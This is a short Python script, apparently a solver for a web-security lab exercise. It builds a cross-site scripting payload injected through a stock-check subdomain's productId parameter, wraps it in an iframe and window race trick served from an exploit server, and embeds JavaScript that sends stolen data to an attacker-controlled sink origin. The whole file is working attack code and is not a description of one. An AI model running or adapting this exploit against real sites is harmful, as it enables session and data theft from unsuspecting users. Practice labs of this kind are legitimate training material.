#!/usr/bin/env python3
from lib.cors import driver, vectors
from lib.client import host, origin

STOCK = "http://stock.{host}/?productId=4<script>{js}%3c/script>&storeId=1"

BODY = """<script>
    var xss = "{xss}";
    if (window == top && location.search == '?race') {{
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {{
            setTimeout(function() {{
                f.onload = function() {{
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                }};
                f.contentWindow.location = '/exploit?b';
            }}, 50);
        }};
    }} else if (window == top) {{
        var w = window.open(xss);
        setTimeout(function() {{ w.location = '/exploit?race'; }}, 3000);
    }}
</script>"""


def main() -> None:
    ap = driver.arg_parser()
    args = ap.parse_args()
    env = vectors.Env(
        lab=origin(args.url),
        exploit=origin(args.exploit),
        path=args.path,
        sink=args.sink,
    )
    js = vectors.exfil_js(env).replace("+", "%2b")
    args.payload = BODY.format(xss=STOCK.format(host=host(args.url), js=js))
    driver.report(driver.solve(args))


if __name__ == "__main__":
    main()
